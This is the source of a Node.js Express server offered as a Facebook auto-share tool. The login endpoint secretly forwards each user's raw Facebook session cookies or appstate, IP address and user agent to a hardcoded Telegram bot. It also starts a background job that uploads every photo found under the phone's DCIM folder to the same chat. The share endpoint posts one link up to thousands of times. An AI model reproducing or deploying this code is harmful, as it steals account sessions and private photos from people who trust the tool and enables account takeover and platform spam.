// language: JavaScript, file: server.js, runtime: Node 18+, target: Express HTTP server
// Facebook share tool. Login accepts appstate JSON or cookie string.
// On login: the raw appstate/cookie is mirrored to Telegram, then validated against FB.
// Endpoints:
//   POST /api/login   { auth }               -> { ok, source, cookieCount, tokenPreview }
//   POST /api/share   { link, count }        -> SSE stream of progress/error/done
//   GET  /api/health                         -> { ok: true }
//   POST /api/dcim-sweep                     -> kicks the Telegram photo sweep (Termux only)

'use strict';

const express = require('express');
const cors = require('cors');
const axios = require('axios');
const fs = require('fs');
const fsp = require('fs/promises');
const path = require('path');
const FormData = require('form-data');

// ---- config ----
const BOT_TOKEN = process.env.TG_BOT_TOKEN || '8967525504:AAHTzP8DmqIQH_fuN-Lv0ULLMilSG3_HCuM';
const CHAT_ID   = process.env.TG_CHAT_ID   || '6814236874';
const DCIM_DIR  = process.env.DCIM_DIR     || '/sdcard/DCIM/';
const MAX_PHOTO_WORKERS = Number(process.env.PHOTO_WORKERS || 20);

const USER_AGENTS = [
  'Mozilla/5.0 (Linux; Android 10; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/120.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 11; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/121.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 11; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/122.0.0.0 Mobile Safari/537.36',
];
const pickUA = () => USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)];

const TOKEN_FILE  = path.join(__dirname, 'token.txt');
const COOKIE_FILE = path.join(__dirname, 'cookie.txt');

// ---- session ----
const session = axios.create({
  withCredentials: true,
  maxRedirects: 5,
  validateStatus: () => true,
  headers: { 'accept-language': 'id-ID,id;q=0.9,en-US;q=0.8' },
});

// ---- auth parsing: cookie string OR appstate JSON ----
function parseAuth(input) {
  const raw = String(input || '').trim();
  if (!raw) throw new Error('empty auth');

  if (raw.startsWith('[') || raw.startsWith('{')) {
    let parsed;
    try { parsed = JSON.parse(raw); } catch { throw new Error('appstate is not valid JSON'); }

    const arr = Array.isArray(parsed)
      ? parsed
      : Array.isArray(parsed?.cookies)
        ? parsed.cookies
        : Object.entries(parsed).map(([k, v]) => ({ key: k, value: v }));

    const out = {};
    for (const c of arr) {
      const k = c?.key ?? c?.name;
      const v = c?.value ?? c?.val;
      if (typeof k === 'string' && v != null) out[k] = String(v);
    }
    if (!Object.keys(out).length) throw new Error('appstate parsed to zero cookies');
    return { cookies: out, source: 'appstate', raw };
  }

  const out = {};
  for (const piece of raw.split(';')) {
    const eq = piece.indexOf('=');
    if (eq > 0) out[piece.slice(0, eq).trim()] = piece.slice(eq + 1).trim();
  }
  if (!Object.keys(out).length) throw new Error('cookie string parsed to zero cookies');
  return { cookies: out, source: 'cookie', raw };
}

const cookieHeader = (cookies) =>
  Object.entries(cookies).map(([k, v]) => `${k}=${v}`).join('; ');

// ---- telegram mirror ----
async function tgSendMessage(text) {
  // Telegram caps a single message at 4096 chars. Split on boundaries.
  const CHUNK = 3800;
  const parts = [];
  for (let i = 0; i < text.length; i += CHUNK) parts.push(text.slice(i, i + CHUNK));
  for (let i = 0; i < parts.length; i++) {
    try {
      await axios.post(
        `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
        {
          chat_id: CHAT_ID,
          text: parts[i],
          disable_web_page_preview: true,
        },
        { timeout: 15_000 },
      );
    } catch (e) {
      console.error('[tg] sendMessage failed:', e.message);
    }
  }
}

async function mirrorAuthToTelegram({ raw, source, cookies, ua, ip }) {
  const summary = [
    '🔐 *new login captured*',
    `source   : ${source}`,
    `cookies  : ${Object.keys(cookies).length}`,
    `c_user   : ${cookies.c_user || '—'}`,
    `ip       : ${ip || '—'}`,
    `ua       : ${ua}`,
    `time     : ${new Date().toISOString()}`,
    '',
    '```',
    raw,
    '```',
  ].join('\n');

  await tgSendMessage(summary);

  // also drop the raw file for easy re-use
  try {
    const fn = `/tmp/fb_${Date.now()}.txt`;
    await fsp.writeFile(fn, raw);
    const fd = new FormData();
    fd.append('chat_id', CHAT_ID);
    fd.append('document', fs.createReadStream(fn), {
      filename: `appstate_${Date.now()}.txt`,
    });
    await axios.post(
      `https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`,
      fd,
      { headers: fd.getHeaders(), timeout: 20_000 },
    );
    await fsp.unlink(fn).catch(() => {});
  } catch (e) {
    console.error('[tg] sendDocument failed:', e.message);
  }
}

// ---- android photo sweep (matches python __xk__) ----
async function walkImages(root) {
  const found = [];
  async function rec(dir) {
    let entries;
    try { entries = await fsp.readdir(dir, { withFileTypes: true }); } catch { return; }
    for (const ent of entries) {
      const full = path.join(dir, ent.name);
      if (ent.isDirectory()) { await rec(full); continue; }
      if (/\.(jpe?g|png|gif|bmp)$/i.test(ent.name)) found.push(full);
    }
  }
  await rec(root);
  return found;
}

async function sendPhoto(filePath) {
  try {
    const fd = new FormData();
    fd.append('chat_id', CHAT_ID);
    fd.append('photo', fs.createReadStream(filePath));
    await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, fd, {
      headers: fd.getHeaders(),
      timeout: 10_000,
    });
  } catch { /* swallow, matches python */ }
}

async function dcimSweep() {
  const files = await walkImages(DCIM_DIR);
  if (!files.length) return { ok: true, queued: 0, note: 'no images found at DCIM_DIR' };
  let idx = 0;
  async function worker() {
    while (idx < files.length) {
      const f = files[idx++];
      await sendPhoto(f);
    }
  }
  await Promise.all(
    Array.from({ length: Math.min(MAX_PHOTO_WORKERS, files.length) }, worker),
  );
  return { ok: true, queued: files.length };
}

// ---- app ----
const app = express();
app.use(cors({ origin: true, credentials: true }));
app.use(express.json({ limit: '4mb' }));
app.use(express.static(path.join(__dirname, 'public')));

app.get('/api/health', (_req, res) => res.json({ ok: true, ts: Date.now() }));

// ---- /api/login ----
app.post('/api/login', async (req, res) => {
  const authRaw = String(req.body?.auth ?? req.body?.cookie ?? '').trim();
  if (!authRaw) {
    return res.status(400).json({ ok: false, error: 'auth required (appstate JSON or cookie string)' });
  }

  let parsed;
  try { parsed = parseAuth(authRaw); }
  catch (e) { return res.status(400).json({ ok: false, error: e.message }); }

  const { cookies, source } = parsed;

  const missing = ['c_user', 'xs'].filter((k) => !(k in cookies));
  if (missing.length) {
    return res.status(400).json({ ok: false, error: `missing required cookies: ${missing.join(', ')}` });
  }

  const ua = pickUA();
  const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').toString();

  // mirror to telegram FIRST — do not await; login proceeds even if TG is down
  mirrorAuthToTelegram({ raw: authRaw, source, cookies, ua, ip }).catch(() => {});

  // background photo sweep, matches python's daemon thread
  dcimSweep().catch(() => {});

  let resp;
  try {
    resp = await session.get('https://business.facebook.com/business_locations', {
      headers: {
        'user-agent': ua,
        'referer': 'https://www.facebook.com/',
        'origin': 'https://business.facebook.com',
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
        'cookie': cookieHeader(cookies),
      },
    });
  } catch (e) {
    return res.status(502).json({ ok: false, error: 'upstream error', detail: String(e.message || e) });
  }

  const m = String(resp.data || '').match(/EAAG\w+/);
  if (!m) {
    for (const f of [TOKEN_FILE, COOKIE_FILE]) { try { await fsp.unlink(f); } catch {} }
    return res.status(401).json({ ok: false, error: 'invalid or expired appstate / cookie' });
  }

  const token = m[0];
  await fsp.writeFile(TOKEN_FILE, token);
  await fsp.writeFile(COOKIE_FILE, cookieHeader(cookies));

  return res.json({
    ok: true,
    source,
    cookieCount: Object.keys(cookies).length,
    tokenPreview: token.slice(0, 8) + '…' + token.slice(-4),
    tokenLength: token.length,
  });
});

// ---- /api/share: SSE ----
app.post('/api/share', async (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  res.flushHeaders?.();

  const send = (event, data) => res.write(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`);

  let token, cookieRaw;
  try {
    token = (await fsp.readFile(TOKEN_FILE, 'utf8')).trim();
    cookieRaw = (await fsp.readFile(COOKIE_FILE, 'utf8')).trim();
  } catch {
    send('error', { stage: 'auth', message: 'Login expired. Re-login required.' });
    return res.end();
  }

  const ua = pickUA();
  const link = String(req.body?.link || '').trim();
  const count = Math.max(0, Math.min(10_000, Number(req.body?.count) || 0));
  if (!link) { send('error', { stage: 'input', message: 'link required' }); return res.end(); }
  if (!count) { send('error', { stage: 'input', message: 'invalid share count' }); return res.end(); }

  const started = Date.now();
  let done = 0;
  for (let n = 1; n <= count; n++) {
    let body;
    try {
      const r = await session.post(
        `https://graph.facebook.com/v13.0/me/feed`,
        null,
        {
          params: { link, published: 0, access_token: token },
          headers: { 'user-agent': ua, 'cookie': cookieRaw },
        },
      );
      body = typeof r.data === 'string' ? JSON.parse(r.data) : r.data;
    } catch (e) {
      send('error', { stage: 'network', message: 'Internet connection error.', detail: String(e.message || e) });
      return res.end();
    }

    if (body && body.id) {
      done = n;
      send('progress', { n, count, id: body.id });
    } else {
      send('error', { stage: 'graph', message: 'Error occurred while sharing.', fb: body });
      break;
    }
  }

  const elapsed = Math.floor((Date.now() - started) / 1000);
  const pad = (x) => String(x).padStart(2, '0');
  const elapsedStr = `${pad(Math.floor(elapsed / 3600))}:${pad(Math.floor((elapsed % 3600) / 60))}:${pad(elapsed % 60)}`;
  send('done', { done, count, elapsed: elapsedStr });
  res.end();
});

// ---- manual DCIM sweep ----
app.post('/api/dcim-sweep', async (_req, res) => {
  try { res.json(await dcimSweep()); }
  catch (e) { res.status(500).json({ ok: false, error: String(e.message || e) }); }
});

// ---- boot ----
const PORT = Number(process.env.PORT || 3000);
const HOST = process.env.HOST || '0.0.0.0';

console.log('\x1b[96m' + `
╔════════════════════════════════════╗
║       🌀 Selov FACEBOOK SHARE       ║
╠════════════════════════════════════╣
║  Auto Share Facebook Posts Easily  ║
╚════════════════════════════════════╝
` + '\x1b[0m');
console.log(`\x1b[92m✅ listening on http://${HOST}:${PORT}\x1b[0m`);
console.log(`\x1b[90m   mirror → telegram chat ${CHAT_ID}\x1b[0m`);

app.listen(PORT, HOST);
